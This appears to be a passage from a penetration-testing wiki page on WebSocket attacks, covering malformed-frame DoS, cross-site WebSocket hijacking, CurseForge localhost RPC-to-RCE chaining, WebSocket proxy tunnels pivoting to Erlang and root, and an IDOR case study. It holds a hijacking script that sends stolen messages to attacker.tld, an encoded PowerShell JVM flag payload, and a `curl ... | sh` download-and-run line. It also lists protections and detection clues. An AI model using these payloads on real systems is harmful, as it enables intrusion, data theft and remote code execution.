## Websocket Fuzzing — WebSocket DoS: malformed frame “Ping of Death”

Craft WS frames whose header declares a huge payload length but send no body. Some WS servers trust the length and pre‑allocate buffers; setting it near `Integer.MAX_VALUE` can cause Out‑Of‑Memory and a remote unauth DoS. See the example script.

---

## Websocket Fuzzing — CLI and debugging

- Headless fuzzing: `java -jar WebSocketFuzzer-<version>.jar <scriptFile> <requestFile> <endpoint> <baseInput>`
- Enable the WS Logger to capture and correlate messages using internal IDs.
- Use `inc*`/`dec*` helpers on `Connection` to tweak message ID handling in complex adapters.
- Decorators like `@PingPong`/`@Pong` and helpers like `isInteresting()` reduce noise and keep sessions alive.

---

## Websocket Fuzzing — Operational safety

High‑rate WS fuzzing can open many connections and send thousands of messages per second. Malformed frames and high rates may cause real DoS. Use only where permitted.

---

## Cross-site WebSocket hijacking (CSWSH)

**Cross-site WebSocket hijacking**, also known as **cross-origin WebSocket hijacking**, is identified as a specific case of **[Cross-Site Request Forgery (CSRF)](csrf-cross-site-request-forgery.md)** affecting WebSocket handshakes. This vulnerability arises when WebSocket handshakes authenticate solely via **HTTP cookies** without **CSRF tokens** or similar security measures.

Attackers can exploit this by hosting a **malicious web page** that initiates a cross-site WebSocket connection to a vulnerable application. Consequently, this connection is treated as part of the victim's session with the application, exploiting the lack of CSRF protection in the session handling mechanism.

In order for this attack to work, these are the requirements:

- The websocket **authentication must be cookie based**
- The cookie must be accessible from the attackers server (this usually means **`SameSite=None`**) and no **Firefox Total Cookie Protection** enabled in Firefox and no **blocked third-party cookies** in Chrome.
- The WebSocket server must not check the connection's origin, or that check must be bypassable.

Also:

- If the authentication is based on a local connection (to localhost or to a local network) the attack **will be possible** as no current protection forbids it (check [more info here](https://blog.includesecurity.com/2025/04/cross-site-websocket-hijacking-exploitation-in-2025/))

---

## Cross-site WebSocket hijacking (CSWSH) — Origin check disabled in Gorilla WebSocket (CheckOrigin always true)

In Gorilla WebSocket servers, setting `CheckOrigin` to always **return `true`** accepts handshakes from any `Origin`. When the WS endpoint also **lacks authentication**, any page reachable by the victim’s browser (Internet or intranet) can upgrade a socket and start reading/emitting messages cross-site.

```html
<script>
const ws = new WebSocket("ws://victim-host:8025/api/v1/websocket");
ws.onmessage = (ev) => fetch("https://attacker.tld/steal?d=" + encodeURIComponent(ev.data), {mode: "no-cors"});
</script>
```

Impact: real-time exfiltration of streamed data (e.g., captured emails/notifications) without user credentials when any `Origin` is accepted and the endpoint skips authentication.

---

## Cross-site WebSocket hijacking (CSWSH) — Cross Origin + Cookie with a different subdomain

In this blog post [https://snyk.io/blog/gitpod-remote-code-execution-vulnerability-websockets/](https://snyk.io/blog/gitpod-remote-code-execution-vulnerability-websockets/) the attacker managed to **execute arbitrary Javascript in a subdomain** of the domain where the web socket communication was occurring. Because it was a **subdomain**, the **cookie** was being **sent**, and because the **Websocket didn't check the Origin properly**, it was possible to communicate with it and **steal tokens from it**.

---

## Cross-site WebSocket hijacking (CSWSH) — CSWSH Protections

The CSWSH attack is based on the fact that an **user will connect to a malicious page** that will **open a websocket connection** to a web page where the user is already connected and will authenticate as him as the request will send the user's cookies.

Nowadays, it's very easy to prevent this issue:

- **WebSocket server origin validation**: The WebSocket server should validate the connection's `Origin` header so unexpected pages cannot connect.
- **Authentication token**: Instead of relying on a cookie, the WebSocket connection can require an unpredictable per-user token, similar to an anti-CSRF token.
- **SameSite cookie attribute**: Cookies marked `SameSite=Lax` or `Strict` are generally not sent from an attacker's cross-site page to the victim WebSocket endpoint, so cookie-based authentication fails. Browsers also apply **Lax by default** when `SameSite` is omitted. Chromium's “Lax-allowing-unsafe” compatibility behavior can include a cookie created no more than two minutes earlier, but only for qualifying top-level unsafe navigations; it does not normally make a cross-site WebSocket handshake eligible. Verify the target browser's current behavior.
- **Firefox Total Cookie Protection**: Total Cookie Protection isolates cookies to the site where they were created. Each site has its own cookie-storage partition, preventing third parties from linking a user's browsing history. This can make **CSWSH unusable** because the attacker's site cannot cause the victim's partitioned cookie to be sent.
- **Chrome third-party cookie blocking**: Blocking third-party cookies can also prevent an authenticated cookie from being sent to the WebSocket server, even with `SameSite=None`.

---

## Cross-site WebSocket hijacking (CSWSH) — Localhost WebSocket abuse & browser port discovery

Desktop launchers frequently spin up helpers (e.g., CurseForge's `CurseAgent.exe`) that expose JSON-RPC WebSockets on `127.0.0.1:<random_port>`. The browser **does not enforce SOP on loopback sockets**, so any Web page can attempt the handshake. If the agent accepts arbitrary `Origin` values and skips secondary authentication, the IPC surface becomes remotely controllable directly from JavaScript.

#### Enumerating exposed methods

Capture a legitimate session to learn the protocol contract. CurseForge, for instance, emits frames such as `{"type":"method","name":"minecraftTaskLaunchInstance","args":[{...}]}` where `name` is the RPC method and `args` contains structured objects (GUIDs, resolution, flags, etc.). Once this shape is known you can invoke methods such as `createModpack`, `minecraftGetDefaultLocation`, or any other privileged task straight from an injected page.

#### Browser-based port discovery

Because the helper binds to a random high port, the exploit first brute-forces localhost over WebSockets. Chromium-based browsers tolerate ~16k failed upgrades before throttling, which is enough to walk the ephemeral range; Firefox tends to crash or freeze after a few hundred failures, so practical PoCs often target Chromium.

Once a connection survives the handshake and returns protocol-specific data, reuse that socket for the RPC chain.

#### Chaining JSON-RPC methods into RCE

The CurseForge exploit chains two unauthenticated calls:

1. `createModpack` → returns a new `MinecraftInstanceGuid` without user interaction.
2. `minecraftTaskLaunchInstance` → launches that GUID while accepting arbitrary JVM flags through `AdditionalJavaArguments`.

JNI/JVM diagnostic options then provide a turnkey RCE primitive. For example, cap the metaspace to force a crash and leverage the error hook for command execution:

```
-XX:MaxMetaspaceSize=16m -XX:OnOutOfMemoryError="cmd.exe /c powershell -nop -w hidden -EncodedCommand ..."
```

On Unix targets simply swap the payload with `/bin/sh -c 'curl https://attacker/p.sh | sh'`. This works even when you cannot touch the application code—controlling the JVM CLI is enough.

This “create resource → privileged launch” pattern appears often in updaters and launchers. Any time method (1) yields a server-tracked identifier and method (2) executes code or spawns a process with that identifier, check whether user-controlled arguments can be injected.

---

## Cross-site WebSocket hijacking (CSWSH) — Internet-facing WebSocket proxies as localhost TCP tunnels

Some appliances and web apps expose endpoints such as `/wsproxy?host=<dst>&port=<dst>` that **upgrade to WebSocket and then blindly relay arbitrary TCP bytes** to the user-chosen destination. Once the server returns **`101 Switching Protocols`**, treat the socket as an SSRF primitive with **full read/write interaction**, closer to a `gopher://` or `nc` tunnel than to a one-shot HTTP fetch.

When testing these endpoints, do not stop at `127.0.0.1`. Try multiple loopback representations because filters often block only some of them:

```text
localhost
127.0.0.1
0.0.0.0
::1
::ffff:127.0.0.1
```

Also replay the legitimate client headers/parameters when needed (`User-Agent`, `serviceType=SSH`, `serviceType=TELNET`, etc.). In several real cases those values were only cosmetic gates and **did not restrict the tunneled protocol at all**.

#### Pivoting from the tunnel into Erlang RCE

A common next step is tunneling into **localhost-only Erlang distribution** services. If the Erlang cookie is **default, leaked, reused, or hardcoded**, the WebSocket tunnel is enough to complete the node handshake and reach RPC functions such as `os:cmd/1` or `rpc:call(Node, os, cmd, ["id"])`, yielding OS command execution as the Erlang service account without needing the appliance's normal application credentials.

For the Erlang-side tradecraft, see:



#### Chaining tunneled footholds into root via maintenance path traversal

Once you get a low-priv shell through the tunnel, look for **root-owned maintenance workflows** reachable locally only (rollback, hotfix removal, restore, import, upgrade hooks, etc.). A recurring bug class is:

1. The service builds a path like `<trusted-base>/<user_input>`.
2. `../` is not canonicalized away or the final path is not verified to stay below the trusted base.
3. The privileged workflow later performs dangerous actions on the attacker-selected path such as `chmod +x`, `/bin/bash <path> --unattended`, or a root-owned restart hook.

In that situation, use the initial foothold to stage `/tmp/payload.sh` or `/var/tmp/payload.sh`, then supply a traversal like `../../../../../tmp/payload.sh`. This turns an internet-facing WebSocket tunnel into a full **unauthenticated-to-root chain** whenever the same proxy also reaches the localhost maintenance service.

#### Useful detection clues

From a defensive perspective, two high-signal artefacts are:

- access-log entries showing **`101 Switching Protocols`** for WebSocket proxy paths with loopback destinations (`localhost`, `0.0.0.0`, `::ffff:127.0.0.1`)
- maintenance / rollback logs containing **`../` traversal sequences** or execution of scripts from writable paths such as `/tmp` or `/var/tmp`

---

## Race Conditions

Race Conditions in WebSockets are also a thing, [check this information to learn more](race-condition.md#rc-in-websockets).

---

## **WebSocket Smuggling**

This vulnerability could allow you to **bypass reverse proxies restrictions** by making them believe that a **websocket communication was stablished** (even if it isn't true). This could allow an attacker to **access hidden endpoints**. For more information check the following page:

---

## Server-push WebSocket frames as the ID oracle - broadcast user lists hand you the unguessable IDs an auth-less endpoint needs

A chat platform sent NO auth tokens on its HTTP requests even when logged in - the session rode the WebSocket. Burp's WebSocket tab showed server-push frames doing most of the work, including an update_users message broadcast to EVERY connected client (guests included) carrying all online users' usernames, bios, EMAILS, ages and user IDs. The randomized IDs would have made IDOR impractical - but the DELETE /api/auth/account endpoint took a client-supplied user_id with zero ownership/session checks, so the broadcast IDs completed the chain: swap your ID for any broadcast one (skip guest IDs - those are rejected) and the account is deleted, no confirmation, no authz. Same app, second finding, same root cause: the React client's 5-second refreshing_state loop read the localStorage current_user object and sent it verbatim over the WS; the server re-broadcast it to all clients with no schema/binding validation - changing age from 23 to {} crashed other clients' React render (white-screen client DoS), and a production console.log of every WS frame gave a free blueprint of the message structures. Battery: (1) when HTTP requests carry no tokens, assume the session rides the WebSocket - move to Burp's WS tab before concluding the app has no auth; (2) enumerate SERVER-PUSH frames, not just client messages - broadcast lists (online users, presence, typing) leak identifiers and PII to any connected client including unauthenticated ones; (3) harvest every object ID from broadcast frames and replay them into state-changing HTTP AND WS endpoints - the otherwise-unguessable ID is often the only thing standing between you and a destructive IDOR; (4) client-state re-broadcast (localStorage/sessionStorage objects echoed to all clients) means one user's type-confused or malicious values reach every other client - test both the crash leg (type confusion in render) and the script-injection leg; (5) watch the browser console - apps that console.log WS frames in production document their own message schemas for you. Sibling shape in this class: connection-sid replay with per-message identity unbound (see the sid entry in this file).

> Source: https://waleedosamaeg.medium.com/exploiting-websocket-information-disclosure-to-achieve-account-deletion-idor-cc5e180632b3
